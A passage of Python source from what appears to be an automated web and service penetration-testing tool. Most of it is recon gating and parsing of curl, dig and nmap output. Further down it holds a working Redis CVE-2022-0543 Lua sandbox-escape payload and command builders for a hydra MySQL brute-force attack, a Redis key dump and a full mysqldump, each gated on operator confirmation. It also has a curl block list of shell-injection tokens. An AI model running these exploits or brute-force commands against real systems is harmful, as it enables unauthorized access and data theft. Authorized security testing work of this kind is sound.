    if "login" in t:
        return True
    # True auth_* wall tags only (not authz_* — already excluded above).
    if t.startswith("auth_") or t.endswith("_auth") or t == "basic_auth":
        return True
    return False


def _auth_wall_marker_blob(state: SessionState) -> str:
    """Login-response–oriented blob for auth_wall markers (U2).

    Prefer login/header/whatweb notes over the whole findings concat so CMS
    footer chrome ("Sign in with Google") does not freeze Stage-2 forever.
    """
    parts: list[str] = []
    for item in state.findings:
        tag = str(item.get("tag", "")).lower()
        if _tag_feeds_auth_wall_markers(tag):
            parts.append(f"{tag} {item.get('note', '')}")
    if not parts:
        # Fall back to headers/whatweb only — not every evidence excerpt.
        for tag in ("http_headers", "web_fingerprint", "whatweb"):
            note = _finding_note(state, tag)
            if note:
                parts.append(note)
    return " ".join(parts).lower()


def live_attack_surface_evidenced(state: SessionState) -> bool:
    """True when unauth attack candidates / forms / non-auth paths exist (U2)."""
    tags = _finding_tags(state)
    if tags & {
        "xss_candidate",
        "xss_confirmed",
        "xss_exploited",
        "sqlmap_hypothesis",
        "upload_candidate",
        "ssrf_candidate",
        "cmdi_candidate",
        "injection_hypothesis",
        "sqli",
        "directory_listing",
        "content_paths",
        "form_detected",
        "html_form",
        "foothold",
        "admin_access_proven",
        "access_proof",
        "cve_candidate",
        "nuclei_hits",
    }:
        return True
    return alternate_app_path_evidenced(state)

def maybe_stamp_web_surface_gates(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> str | None:
    """Stamp ``empty_surface`` / ``auth_wall`` from recon evidence. Returns tag or None.

    Does not invent walls — requires headers/whatweb/login/CAPTCHA/SSO/paywall
    evidence already in Session findings. Login-redirect-only sensitive paths
    (CTFlearn ``/dashboard`` → Login) stamp ``auth_wall`` without SSO/CAPTCHA
    markers. Does **not** stamp ``empty_surface`` when an alternate app path
    (WebGoat ``/WebGoat``) is known/open, or when SCOPE names a known lab stub
    host (``gruyere.appspot.com`` → ``google-gruyere.appspot.com/start``).
    ``http_unreachable`` wins when active.
    """
    if http_unreachable_active(state):
        return None
    # Known empty stub labs (Gruyere): follow live teaching app — never skip Stage-2.
    if lab_stub_host_in_scope(approved_targets):
        apply_lab_host_aliases(state, approved_targets)
    tags = _finding_tags(state)
    headers = _finding_note(state, "http_headers") or ""
    whatweb = (
        _finding_note(state, "web_fingerprint")
        or _finding_note(state, "whatweb")
        or _finding_note(state, "tech_stack")
        or ""
    )
    blob = " ".join(
        f"{item.get('tag', '')} {item.get('note', '')}" for item in state.findings
    ).lower()
    for ref in state.evidence_refs:
        blob += " " + str(ref.get("excerpt", "")).lower()
    surface_blob = f"{headers} {whatweb} {blob}".lower()
    alt_app = alternate_app_path_evidenced(
        state, approved_targets=approved_targets, surface_blob=surface_blob
    )
    lab_alias = lab_stub_host_in_scope(approved_targets) or "lab_host_alias" in tags

    if "empty_surface" in tags:
        # U2: clear sticky false positive on non-root 2xx / forms / lab alias.
        if alt_app or lab_alias or live_attack_surface_evidenced(state):
            state.findings = [
                item
                for item in state.findings
                if str(item.get("tag", "")).lower() != "empty_surface"
            ]
            tags = _finding_tags(state)
        else:
            return "empty_surface"
    if "auth_wall" in tags:
        # U2: heal sticky auth_wall when real attack surface / non-auth paths appear,
        # or when markers were only social-login chrome without a true wall.
        if live_attack_surface_evidenced(state) and not login_redirect_only_surface_evidenced(
            state, surface_blob=surface_blob
        ):
            marker_blob = _auth_wall_marker_blob(state)
            still_walled = any(m in marker_blob for m in _AUTH_WALL_MARKERS) and not (
                tags
                & {
                    "xss_candidate",
                    "ssrf_candidate",
                    "upload_candidate",
                    "cmdi_candidate",
                    "sqlmap_hypothesis",
                    "cve_candidate",
                }
            )
            if not still_walled:
                state.findings = [
                    item
                    for item in state.findings
                    if str(item.get("tag", "")).lower() != "auth_wall"
                ]
                tags = _finding_tags(state)
            else:
                return "auth_wall"
        else:
            return "auth_wall"

    statuses = re.findall(r"(?i)\bstatus=(\d{3})\b", headers)
    headers_404_only = bool(statuses) and all(s == "404" for s in statuses)
    whatweb_404 = bool(
        re.search(
            r"(?i)\[404\b|404\s+not\s+found|title\[404|page\s+not\s+found|"
            r"error:\s*page\s+not\s+found|not\s+found\s+on\s+this\s+server",
            f"{whatweb} {headers}",
        )
    )
    formish = tags & {"login_form", "form_detected", "html_form", "login_candidate"}
    has_200 = bool(re.search(r"(?i)\bstatus=200\b", headers))
    # Gruyere-class: universal edge 404, no forms / interactive app.
    # WebGoat-class: ``/`` 404 but ``/WebGoat`` known — do not stamp empty.
    # Known lab stub hosts (gruyere.appspot.com) → alias, not empty_surface.
    if (
        (headers_404_only or (whatweb_404 and not has_200))
        and not formish
        and not alt_app
        and not lab_alias
    ):
        upsert_finding(
            state,
            tag="empty_surface",
            source="surface_gate",
            note=(
                "HTTP edge returns 404-only / no interactive app content "
                "(empty App Engine–class surface)"
            )[:360],
        )
        return "empty_surface"

    # Unauth *attack* candidates only — content_paths / login forms alone are not
    # enough to skip auth_wall (CTFlearn /dashboard→Login still walls).
    attack_surface = tags & {
        "xss_candidate",
        "xss_confirmed",
        "xss_exploited",
        "sqlmap_hypothesis",
        "upload_candidate",
        "ssrf_candidate",
        "cmdi_candidate",
        "injection_hypothesis",
        "sqli",
        "directory_listing",
        "app_class_dvwa",
        "app_class_asp_classic",
        "app_class_asp_net",
        "app_class_xss_game",
        "app_class_graphql",
        "app_class_rest_api",
        "foothold",
        "admin_access_proven",
        "access_proof",
        "cve_candidate",
    }
    # U2: match auth markers on login-oriented notes, not whole-session chrome.
    wall_hit = any(m in _auth_wall_marker_blob(state) for m in _AUTH_WALL_MARKERS)
    # Explicit auth/SSO/CAPTCHA/paywall with no unauth attack candidates.
    if wall_hit and not attack_surface:
        upsert_finding(
            state,
            tag="auth_wall",
            source="surface_gate",
            note=(
                "Login/SSO/CAPTCHA/paywall evidence without unauthenticated "
                "attack surface — document wall & stop Stage-2 burn"
            )[:360],
        )
        return "auth_wall"

    # Login-redirect / login-form-only on sensitive paths (no SSO/CAPTCHA required).
    if (
        not attack_surface
        and login_redirect_only_surface_evidenced(state, surface_blob=surface_blob)
    ):
        upsert_finding(
            state,
            tag="auth_wall",
            source="surface_gate",
            note=(
                "Login-redirect / login-form-only on sensitive path "
                "(e.g. /dashboard → Login) — auth wall without SSO/CAPTCHA markers"
            )[:360],
        )
        return "auth_wall"

    # Login/register-only path surface (no other content paths / candidates).
    if tags & {"login_form", "login_candidate", "basic_auth", "auth_required"} and not attack_surface:
        host = ""
        try:
            host = _session_approved_host(state, None) or ""
        except Exception:  # noqa: BLE001
            host = ""
        paths = [
            str(e.get("path", "")).lower()
            for e in extract_session_paths(state, approved_host=host or None)
            if str(e.get("path", "")).strip()
        ]
        non_auth = [
            p
            for p in paths
            if p not in {"/", ""}
            and not path_looks_like_login(p)
            and not path_is_sensitive_auth_gated(p)
            and not any(
                tok in p
                for tok in (
                    "/register",
                    "/signup",
                    "/sign-up",
                    "/forgot",
                    "/reset",
                    "/users",
                    "/account",
                    "/login",
                    "/signin",
                    "/sign-in",
                )
            )
        ]
        if not non_auth and (
            wall_hit
            or tags & {"basic_auth", "auth_required", "login_form", "login_candidate"}
        ):
            upsert_finding(
                state,
                tag="auth_wall",
                source="surface_gate",
                note=(
                    "Auth-only surface (login/SSO/account paths) — no unauth "
                    "attack leaves evidenced"
                )[:360],
            )
            return "auth_wall"
    return None


def maybe_seed_http_unreachable_preflight(
    state: SessionState,
    approved_targets: Iterable[str],
) -> bool:
    """Stage-1 cheap HTTP preflight before infer_attack_app_class live GET storms.

    When the primary probe fails, runs ordered in-SCOPE ``http_unreachable``
    bypasses (scheme flip / TLS-retry / alt ports / IP+Host / scoped www) before
    fail-fast. Soft-clears the gate only on a proven live response (≠ Access);
    curl headers count as live when urllib TLS failed.
    """
    # Already unreachable: still try bypass once before keeping fail-fast.
    if http_unreachable_active(state):
        try:
            from blazar_core.http_unreachable_bypass import (
                maybe_run_http_unreachable_bypass,
            )

            approved_list = (
                approved_targets
                if isinstance(approved_targets, list)
                else list(approved_targets or ())
            )
            still_dead = maybe_run_http_unreachable_bypass(state, approved_list)
            if isinstance(approved_targets, list) and approved_list != list(
                approved_targets
            ):
                approved_targets[:] = list(approved_list)
            return still_dead
        except Exception:  # noqa: BLE001 — bypass must not break Stage 1
            return True
    if http_response_evidence(state):
        return False
    if "http_preflight_done" in _finding_tags(state):
        return http_unreachable_active(state)
    # Known stub labs (gruyere.appspot.com): probe the live teaching app first.
    probe_approved = apply_lab_host_aliases(state, list(approved_targets or ()))
    if isinstance(approved_targets, list) and probe_approved != list(approved_targets):
        approved_targets[:] = probe_approved
    # Prefer deep-path SCOPE (WebGoat ``/WebGoat/``) over bare origin ``/``.
    probe_url = primary_web_base_url(probe_approved) or primary_web_origin(
        probe_approved
    ) or ""
    if not probe_url.startswith(("http://", "https://")):
        return False
    try:
        from exploit_engine import http_preflight

        reachable, detail = http_preflight(probe_url)
    except Exception:  # noqa: BLE001 — preflight must not break Stage 1
        return False
    upsert_finding(
        state,
        tag="http_preflight_done",
        source="preflight",
        note=(detail or "http preflight")[:220],
    )
    if reachable:
        # Reachable 404-only edge: seed status for empty_surface gate so Stage-2
        # skips before generic XSS burn — not http_unreachable. Known lab stubs
        # (Gruyere) are alias-expanded above and must not trip empty_surface.
        status_m = re.search(r"(?i)\bHTTP\s+(\d{3})\b", detail or "")
        if status_m and status_m.group(1) == "404":
            if "http_headers" not in _finding_tags(state):
                upsert_finding(
                    state,
                    tag="http_headers",
                    source="preflight",
                    note=f"status={status_m.group(1)} (preflight)",
                )
            maybe_stamp_web_surface_gates(state, approved_targets=probe_approved)
        return False
    upsert_finding(
        state,
        tag="http_unreachable",
        source="preflight",
        note=(detail or "HTTP preflight: no response")[:360],
    )
    os.environ["BLAZAR_HTTP_DEAD"] = "1"
    # Ordered in-SCOPE bypasses before permanent fail-fast / Stage-2 abort.
    try:
        from blazar_core.http_unreachable_bypass import try_http_unreachable_bypasses

        approved_list = (
            approved_targets
            if isinstance(approved_targets, list)
            else list(probe_approved)
        )
        bypass = try_http_unreachable_bypasses(state, approved_list)
        if isinstance(approved_targets, list) and approved_list != list(approved_targets):
            approved_targets[:] = list(approved_list)
        if bypass.cleared:
            return False
    except Exception:  # noqa: BLE001 — bypass must not break Stage 1
        pass
    return True


def recon_surface_ready(state: SessionState) -> bool:
    """True when Stage 1 produced a real attack surface for Stage 2."""
    tags = _finding_tags(state)
    if "dns_failed" in tags and "open_ports" not in tags and "web_fingerprint" not in tags:
        return False
    # Web-URL campaigns: open ports alone must not unlock Stage 2 when HTTP is dead.
    if http_unreachable_active(state) and not (
        tags & {"ftp_service", "ssh_service", "redis_service", "mysql_service", "redis_unauth"}
    ):
        # Service evidence still counts as surface; pure HTTP-dead does not.
        if not any(
            t in tags
            for t in ("ftp_service", "ssh_open", "mysql_open", "redis_open")
        ):
            # Still allow surface when non-web findings exist beyond http_unreachable.
            non_http = tags - {
                "http_unreachable",
                "dns",
                "dns_records",
                "open_ports",
                "ports",
                "whois",
            }
            if not non_http:
                return False
    for tag in ("web_fingerprint", "tech_stack", "open_ports"):
        note = _finding_note(state, tag)
        if note and not _note_looks_failed_or_empty(note):
            # open_ports alone is not enough when HTTP is known-dead on a web campaign.
            if tag == "open_ports" and http_unreachable_active(state):
                continue
            return True
    headers = _finding_note(state, "http_headers") or ""
    if headers and not _note_looks_failed_or_empty(headers):
        if re.search(r"(?i)\bstatus=\d{3}\b", headers) or re.search(
            r"(?i)\bHTTP/\d", headers
        ):
            return True
    return False


def recon_block_reason(state: SessionState) -> str | None:
    """Operator-facing reason to skip Stage 2 when recon has no usable surface."""
    maybe_stamp_web_surface_gates(state)
    code = web_attack_block_code(state)
    if code:
        return http_attack_skip_reason(state)
    if recon_surface_ready(state):
        return None
    blob = " ".join(
        f"{item.get('tag', '')} {item.get('note', '')}" for item in state.findings
    ).lower()
    for ref in state.evidence_refs:
        blob += " " + str(ref.get("excerpt", "")).lower()
    if "dns_failed" in _finding_tags(state) or any(
        m in blob
        for m in (
            "failed to resolve",
            "temporary failure in name resolution",
            "name or service not known",
        )
    ):
        return (
            "DNS/network failure — target could not be resolved or reached. "
            "Check connectivity/DNS (disable broken resolvers / anonsurf if needed), "
            "then re-run. Stage 2 not offered on empty evidence."
        )
    return (
        "Recon produced no usable surface (no open ports / web fingerprint / HTTP headers). "
        "Fix network or verify the target URL, then re-run — Stage 2 deferred."
    )


def _step_is_local_only(step: dict[str, Any]) -> bool:
    hints = {str(tool).lower() for tool in step.get("tool_hints", []) if str(tool).strip()}
    return bool(hints) and hints <= _LOCAL_ONLY_BINARIES


def _strip_ansi(text: str) -> str:
    """Strip CSI sequences (colors ``m``, erase-line ``K``, cursor moves, …)."""
    return _ANSI_RE.sub("", text or "")


def _parse_dig_ips(output: str) -> list[str]:
    ips: list[str] = []
    seen: set[str] = set()
    for line in (output or "").splitlines():
        token = line.strip().split()[0] if line.strip() else ""
        if _IPV4_RE.match(token) or (_IPV6_RE.match(token) and ":" in token):
            if token not in seen:
                seen.add(token)
                ips.append(token)
    if not ips:
        for match in re.finditer(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", output or ""):
            token = match.group(0)
            if token not in seen and not token.startswith("127."):
                seen.add(token)
                ips.append(token)
    return ips


def _parse_dig_records_summary(output: str) -> str:
    """Summarize dig A/AAAA/MX/NS/TXT answer lines (METATRON-style multi-RR)."""
    by_type: dict[str, list[str]] = {"A": [], "AAAA": [], "MX": [], "NS": [], "TXT": []}
    for line in (output or "").splitlines():
        clean = " ".join(line.split())
        if not clean or clean.startswith(";"):
            continue
        parts = clean.split()
        if len(parts) < 4:
            if parts and _IPV4_RE.match(parts[0]):
                by_type["A"].append(parts[0])
            continue
        rr = ""
        rdata_idx = -1
        for idx, tok in enumerate(parts):
            up = tok.upper()
            if up in by_type:
                rr = up
                rdata_idx = idx + 1
                break
        if not rr or rdata_idx < 0:
            continue
        rdata = " ".join(parts[rdata_idx:]).strip().strip('"')
        if rdata and rdata not in by_type[rr]:
            by_type[rr].append(rdata[:120])
    chunks: list[str] = []
    for rr in ("A", "AAAA", "MX", "NS", "TXT"):
        vals = by_type[rr][:4]
        if vals:
            chunks.append(f"{rr}=" + ", ".join(vals))
    if chunks:
        return "; ".join(chunks)
    ips = _parse_dig_ips(output)
    if ips:
        return f"A/AAAA → {', '.join(ips)}"
    return "dns lookup evidence"


_SECURITY_HEADER_KEYS = (
    "strict-transport-security",
    "x-frame-options",
    "content-security-policy",
    "x-content-type-options",
    "referrer-policy",
    "permissions-policy",
)


def _parse_http_headers_note(output: str) -> tuple[str, str]:
    """Return (http_headers note, security_headers note) from curl -sI output."""
    text = _strip_ansi(output or "")
    status_m = re.search(r"(?im)^HTTP/\S+\s+(\d{3})\b", text)
    server_m = re.search(r"(?im)^server:\s*(.+)$", text)
    loc_m = re.search(r"(?im)^location:\s*(.+)$", text)
    # N56: keep X-Powered-By PHP for version-gate fingerprinting.
    xpb_m = re.search(r"(?im)^x-powered-by:\s*(.+)$", text)
    present: list[str] = []
    missing: list[str] = []
    for key in _SECURITY_HEADER_KEYS:
        if re.search(rf"(?im)^{re.escape(key)}\s*:", text):
            present.append(key)
        elif status_m:
            missing.append(key)
    bits: list[str] = []
    if status_m:
        bits.append(f"status={status_m.group(1)}")
    if server_m:
        bits.append(f"server={server_m.group(1).strip()[:80]}")
    if xpb_m:
        bits.append(f"x-powered-by={xpb_m.group(1).strip()[:80]}")
    if loc_m:
        bits.append(f"location={loc_m.group(1).strip()[:120]}")
    if present:
        bits.append("security=" + ",".join(present))
    http_note = "; ".join(bits) if bits else (text[:160] if text else "headers evidence")
    if missing and status_m:
        sec_note = "missing " + ", ".join(missing[:5])
        if present:
            sec_note = f"present={','.join(present)}; {sec_note}"
    elif present:
        sec_note = "present=" + ",".join(present)
    else:
        sec_note = "no security-header evidence yet"
    return http_note[:220], sec_note[:220]


def _parse_blazar_dual_scheme_headers(output: str) -> tuple[str, str, bool]:
    """Parse blazar-headers dual blocks; True when any scheme returned usable status."""
    text = _strip_ansi(output or "")
    parts = re.split(r"\[(HTTP Headers|HTTPS Headers)\]\s*\n", text)
    best_http = ""
    best_sec = ""
    any_ok = False
    idx = 1
    while idx + 1 < len(parts):
        block = parts[idx + 1]
        http_note, sec_note = _parse_http_headers_note(block)
        if http_note and not _note_looks_failed_or_empty(http_note):
            if re.search(r"(?i)\bstatus=\d{3}\b", http_note):
                any_ok = True
                best_http = http_note
                best_sec = sec_note
        idx += 2
    if not any_ok:
        combined_http, combined_sec = _parse_http_headers_note(text)
        if combined_http and re.search(r"(?i)\bstatus=\d{3}\b", combined_http):
            if not _note_looks_failed_or_empty(combined_http):
                return combined_http, combined_sec, True
    return best_http, best_sec, any_ok


def build_dig_records(host: str) -> str:
    """Multi-RR dig (A/AAAA/MX/NS/TXT) — METATRON-inspired, single argv."""
    raw = (host or "").strip()
    if raw.lower().startswith(("http://", "https://")):
        parsed = urlparse(raw)
        raw = parsed.hostname or raw
    name = raw.strip().strip("[]").rstrip(".")
    if not name:
        name = "localhost"
    return (
        f"dig +noall +answer +timeout=5 "
        f"{name} A {name} AAAA {name} MX {name} NS {name} TXT"
    )


def build_curl_headers(origin: str) -> str:
    """Header-only probe command (dual scheme via blazar-headers in-process)."""
    url = (origin or "").strip()
    if not url:
        return "blazar-headers http://localhost/"
    if not url.lower().startswith(("http://", "https://")):
        url = f"https://{url}"
    parsed = urlparse(url)
    if not (parsed.path or "").strip("/"):
        url = url.rstrip("/") + "/"
    return f"blazar-headers {url}"


def _curl_is_header_safe(args: Sequence[str]) -> bool:
    """True only for curl -sI/-I header fetches (no body download / POST / -o)."""
    tokens = [str(a) for a in args]
    if not tokens:
        return False
    joined = " ".join(tokens).lower()
    padded = f" {joined} "
    forbidden = (
        " -o ",
        " --output",
        " -O ",
        " --remote-name",
        " -d ",
        " --data",
        " --form",
        " -F ",
        " -T ",
        " --upload",
        " -x post",
        " -x put",
        " -x patch",
        " -x delete",
        "|",
        "$(",
        "`",
    )
    if any(f in padded for f in forbidden):
        return False
    has_head = False
    for tok in tokens:
        t = tok.strip()
        if t in {"-I", "--head", "-sI", "-Is", "-SI"}:
            has_head = True
        if t.startswith("-") and not t.startswith("--") and "I" in t[1:] and "=" not in t:
            has_head = True
    if not has_head:
        return False
    urls = [t for t in tokens if t.lower().startswith(("http://", "https://"))]
    return len(urls) == 1


def run_blazar_headers(origin: str) -> tuple[int, str, str]:
    """Run curl -sI for http and https variants (METATRON-style dual headers)."""
    import subprocess

    raw = (origin or "").strip()
    if not raw:
        return 2, "", "blazar-headers requires: blazar-headers https://host/"
    if not raw.lower().startswith(("http://", "https://")):
        raw = f"https://{raw}"
    parsed = urlparse(raw)
    host = parsed.hostname or ""
    if not host:
        return 2, "", "blazar-headers: could not parse host from origin"
    port = parsed.port
    path = parsed.path or "/"
    if port and port not in {80, 443}:
        http_url = f"http://{host}:{port}{path}"
        https_url = f"https://{host}:{port}{path}"
    else:
        http_url = f"http://{host}{path}"
        https_url = f"https://{host}{path}"

    def _one(url: str) -> str:
        def _run(argv: list[str]) -> str:
            try:
                proc = subprocess.run(
                    argv,
                    capture_output=True,
                    text=True,
                    timeout=20,
                    check=False,
                )
                out = (proc.stdout or "").strip()
                err = (proc.stderr or "").strip()
                if out and err:
                    return out + "\n[STDERR]\n" + err
                return out or err or "[!] Tool returned no output."
            except FileNotFoundError:
                return "[!] curl not found — install with: sudo apt install curl"
            except subprocess.TimeoutExpired:
                return f"[!] Timed out: {' '.join(argv[:3])} {url}"
            except Exception as exc:  # noqa: BLE001
                return f"[!] curl error: {type(exc).__name__}: {exc}"

        # Operator Cookie / Basic (BLAZAR_HTTP_COOKIE / SESSION_COOKIE / BLAZAR_HTTP_BASIC).
        auth_argv: list[str] = []
        for hk, hv in operator_http_headers().items():
            if hv:
                auth_argv.extend(["-H", f"{hk}: {hv}"])

        head = _run(
            ["curl", "-sI", "--max-time", "10", "--location", "-k", *auth_argv, url]
        )
        # Some fronts 405 HEAD while allowing GET — fall back to headers from GET.
        if re.search(r"(?im)^HTTP/\S+\s+405\b", head or ""):
            get_hdrs = _run(
                [
                    "curl",
                    "-sL",
                    "-D",
                    "-",
                    "-o",
                    "/dev/null",
                    "--max-time",
                    "10",
                    "-k",
                    "-A",
                    "Mozilla/5.0",
                    *auth_argv,
                    url,
                ]
            )
            if get_hdrs and "[!]" not in get_hdrs[:12]:
                return (
                    head
                    + "\n[note] HEAD returned 405; retrying with GET for status/headers\n"
                    + get_hdrs
                )
        return head

    if raw.lower().startswith("https://"):
        order = [("HTTPS Headers", https_url), ("HTTP Headers", http_url)]
    else:
        order = [("HTTP Headers", http_url), ("HTTPS Headers", https_url)]
    blocks = [f"[{label}]\n{_one(url)}" for label, url in order]
    return 0, "\n\n".join(blocks) + "\n", ""


def _parse_nmap_ports(output: str) -> list[str]:
    ports: list[str] = []
    for match in _NMAP_PORT_LINE_RE.finditer(output or ""):
        ports.append(f"{match.group(1)}/{match.group(2)} {match.group(3)} {match.group(4)}")
    return ports


def _nmap_state_is_open(state: str) -> bool:
    """True only for nmap STATE ``open`` — not ``open|filtered`` or ``filtered``."""
    return (state or "").strip().lower() == "open"


def _parse_nmap_open_ports(output: str) -> list[str]:
    open_ports: list[str] = []
    for match in _NMAP_PORT_LINE_RE.finditer(output or ""):
        if _nmap_state_is_open(match.group(3)):
            open_ports.append(f"{match.group(1)}/{match.group(2)} {match.group(3)} {match.group(4)}")
    return open_ports


def _parse_nmap_service_products(output: str) -> list[dict[str, str]]:
    """Open port → service/product rows from nmap ``-sV``-style lines."""
    rows: list[dict[str, str]] = []
    for match in re.finditer(
        r"(?im)^(\d+)/(tcp|udp)\s+(open\|filtered|filtered\|open|open|closed|filtered)\s+(\S+)(?:\s+(.*))?$",
        output or "",
    ):
        if not _nmap_state_is_open(match.group(3)):
            continue
        port = match.group(1)
        service = (match.group(4) or "").strip()
        product = " ".join((match.group(5) or "").split())
        rows.append({"port": port, "service": service.lower(), "product": product})
    return rows


def build_searchsploit_query(product: str) -> str:
    """CONFIRM-gated searchsploit list query (``-x`` is a separate follow-up recipe)."""
    cleaned = re.sub(r"[^\w.\s+\-/]", " ", product or "")
    cleaned = " ".join(cleaned.split())[:80]
    if not cleaned:
        return ""
    # Quote keeps multi-token products intact without allowing shell metacharacters.
    return f'searchsploit --disable-colour "{cleaned}"'


def build_searchsploit_exploit(exploit_path: str) -> str:
    """CONFIRM-gated ``searchsploit -x`` for a path from a prior list hit (R2)."""
    cleaned = (exploit_path or "").strip().strip("'\"")
    # Refuse shell metacharacters / absolute escapes outside exploit-db style paths.
    if not cleaned or any(ch in cleaned for ch in (";", "|", "&", "`", "$", "\n", " ")):
        return ""
    if ".." in cleaned:
        return ""
    return f"searchsploit -x {cleaned}"


def build_ftp_anon_check(
    host: str,
    *,
    state: SessionState | None = None,
    environ: Mapping[str, str] | None = None,
) -> str:
    """CONFIRM-only anonymous FTP probe via safe NSE (not vuln/exploit/brute)."""
    t = nmap_timing_flag(state, environ=environ)
    return f"nmap -sT -Pn {t} -p 21 --script ftp-anon {host}"


def build_redis_info_check(
    host: str,
    *,
    port: str = "6379",
    state: SessionState | None = None,
    environ: Mapping[str, str] | None = None,
) -> str:
    """CONFIRM-only Redis discovery via safe ``redis-info`` NSE (not redis-brute)."""
    p = (port or "6379").strip() or "6379"
    t = nmap_timing_flag(state, environ=environ)
    return f"nmap -sT -Pn {t} -p {p} --script redis-info {host}"


def build_redis_cli_ping(host: str, *, port: str = "6379") -> str:
    """CONFIRM-only unauthenticated Redis PING (proof-of-reachability)."""
    p = (port or "6379").strip() or "6379"
    return f"redis-cli -h {host} -p {p} --raw PING"


def build_redis_cli_keys(host: str, *, port: str = "6379") -> str:
    """CONFIRM-gated Redis KEYS dump (R2; FLUSH/CONFIG still ALWAYS_BLOCKED)."""
    p = (port or "6379").strip() or "6379"
    return f"redis-cli -h {host} -p {p} --raw KEYS '*'"


# CVE-2022-0543 class: Debian/Ubuntu packaged Redis Lua sandbox escape via
# package.loadlib → luaopen_io. CONFIRM-gated only — never silent auto-RCE.
# Prefer multi-path loadlib (CipherHeart / Debian amd64 packaging).
_REDIS_CVE_2022_0543_LUA = (
    'local paths={"/usr/lib/x86_64-linux-gnu/liblua5.1.so.0",'
    '"/usr/lib/x86_64-linux-gnu/liblua5.1.so.0.0.0",'
    '"/usr/lib/liblua5.1.so.0"};'
    "local io_l=nil;"
    "for i=1,#paths do io_l=package.loadlib(paths[i],\"luaopen_io\"); "
    "if io_l then break end end;"
    'if not io_l then return "loadlib_failed" end;'
    'local io=io_l(); local f=io.popen("id","r"); '
    'local out=f:read("*a"); f:close(); return out'
)
_REDIS_VERSION_RE = re.compile(
    r"(?i)(?:redis_version\s*:\s*|Version:\s*|Redis key-value store\s+)"
    r"(\d+\.\d+(?:\.\d+)?)"
)


def parse_redis_version(text: str) -> str | None:
    """Extract Redis version from INFO / redis-info NSE / -sV banners."""
    match = _REDIS_VERSION_RE.search(text or "")
    return match.group(1).strip() if match else None


def redis_debian_packaging_signals(text: str) -> bool:
    """True when output looks like Debian/Ubuntu packaged Redis (0543 class)."""
    blob = text or ""
    low = blob.lower()
    if "/etc/redis/" in low or "config_file:/etc/redis" in low:
        return True
    if re.search(
        r"(?i)operating\s+system:\s*linux\s+\d+\.\d+\.\d+-\d+-(?:amd64|arm64)",
        blob,
    ):
        return True
    if re.search(r"(?i)\bos:linux\s+\d+\.\d+\.\d+-\d+-(?:amd64|arm64)", blob):
        return True
    return False


def redis_version_matches_cve_2022_0543(version: str) -> bool:
    """Heuristic version window for Debian Lua sandbox CVE-2022-0543 class labs."""
    parts = (version or "").strip().split(".")
    if len(parts) < 2:
        return False
    try:
        major, minor = int(parts[0]), int(parts[1])
    except ValueError:
        return False
    if major in {4, 5}:
        return True
    if major == 6 and minor == 0:
        return True
    return False


def redis_cve_2022_0543_evidenced(state: SessionState) -> bool:
    """True when session already stamped a Lua/0543 candidate from INFO evidence."""
    tags = _finding_tags(state)
    if "redis_cve_2022_0543_candidate" in tags:
        return True
    if "redis_rce" in tags:
        return True
    note = (
        _finding_note(state, "redis_version")
        or _finding_note(state, "redis_info_done")
        or _finding_note(state, "redis_unauth")
        or _finding_note(state, "service_product")
        or ""
    )
    version = parse_redis_version(note)
    if not version:
        return False
    if version == "5.0.7":
        return True
    return redis_version_matches_cve_2022_0543(version) and (
        redis_debian_packaging_signals(note) or "debian" in note.lower()
    )


def build_redis_cve_2022_0543(host: str, *, port: str = "6379") -> str:
    """CONFIRM-gated redis-cli EVAL PoC for Debian Lua sandbox RCE (CVE-2022-0543).

    FLUSH/CONFIG/MODULE LOAD/redis-brute stay ALWAYS_BLOCKED. Uses ``id`` only.
    """
    import shlex

    p = (port or "6379").strip() or "6379"
    return (
        f"redis-cli -h {host} -p {p} --raw EVAL "
        f"{shlex.quote(_REDIS_CVE_2022_0543_LUA)} 0"
    )


def is_redis_rce_intent(text: str) -> bool:
    """Operator asked for Redis Lua/0543 RCE (``use redis-rce``)."""
    low = (text or "").strip().lower()
    if not low:
        return False
    if re.search(
        r"\b(?:use|try|run|do|fire|exploit)\s+"
        r"(?:redis-?rce|redis\s+rce|cve-?2022-?0543|0543)\b",
        low,
    ):
        return True
    needles = (
        "use redis-rce",
        "use redis rce",
        "redis-rce",
        "redis lua",
        "lua sandbox",
        "cve-2022-0543",
        "cve 2022-0543",
        "package.loadlib",
    )
    return any(n in low for n in needles)


def maybe_stamp_redis_cve_2022_0543_candidate(
    state: SessionState,
    *,
    output: str,
    source: str,
) -> bool:
    """Stamp ``redis_cve_2022_0543_candidate`` when INFO/version matches 0543 class."""
    blob = output or ""
    version = parse_redis_version(blob)
    if version:
        upsert_finding(
            state,
            tag="redis_version",
            source=source,
            note=f"redis_version:{version}",
        )
    debian = redis_debian_packaging_signals(blob)
    tags = _finding_tags(state)
    unauth = bool(tags & {"redis_unauth", "redis_info_done"})
    if not version and not debian:
        return False
    match = False
    if version == "5.0.7":
        match = True
    elif version and redis_version_matches_cve_2022_0543(version) and debian:
        match = True
    elif debian and unauth:
        match = True
    if not match:
        return False
    detail = version or "unknown"
    signal = "debian packaging" if debian else "version match"
    upsert_finding(
        state,
        tag="redis_cve_2022_0543_candidate",
        source=source,
        note=(
            f"CVE-2022-0543 class candidate (Redis {detail}; {signal}) — "
            "CONFIRM redis-cli EVAL / use redis-rce (hypothesis until PoC)"
        )[:400],
    )
    return True


def build_hydra_mysql(host: str, *, port: str = "3306") -> str:
    """CONFIRM-gated hydra mysql listener brute when port 3306 was observed."""
    users, passes = resolve_hydra_wordlists()
    p = (port or "3306").strip() or "3306"
    port_flag = f" -s {p}" if p != "3306" else ""
    return (
        f"hydra -I -L {users} -P {passes} -t 4 -w {_HYDRA_WAIT_SECS} -f{port_flag} "
        f"{host} mysql"
    )


def build_mysql_dump(
    host: str,
    *,
    user: str = "root",
    password: str = "",
    port: str = "3306",
) -> str:
    """CONFIRM-gated mysqldump of all DBs (R2). Empty password uses ``-p`` prompt-safe form skipped via empty."""
    p = (port or "3306").strip() or "3306"
    u = re.sub(r"[^\w.-]", "", user or "root") or "root"
    # Prefer mysqldump when available; password via MYSQL_PWD is avoided — use -p'...' only for empty-safe.
    if password:
        # Strip shell metacharacters from password for argv safety.
        pw = password.replace("'", "")
        return f"mysqldump -h {host} -P {p} -u {u} -p'{pw}' --all-databases"
    return f"mysqldump -h {host} -P {p} -u {u} -p'' --all-databases"


def ollama_model_cascade(primary: str | None = None) -> list[str]:
    """Ordered Ollama models: primary then fallbacks (env overrides defaults).

    Primary resolution: explicit arg → ``BLAZAR_MODEL`` → ``OLLAMA_MODEL`` → default.
    """
    chosen = (
        (primary or "").strip()
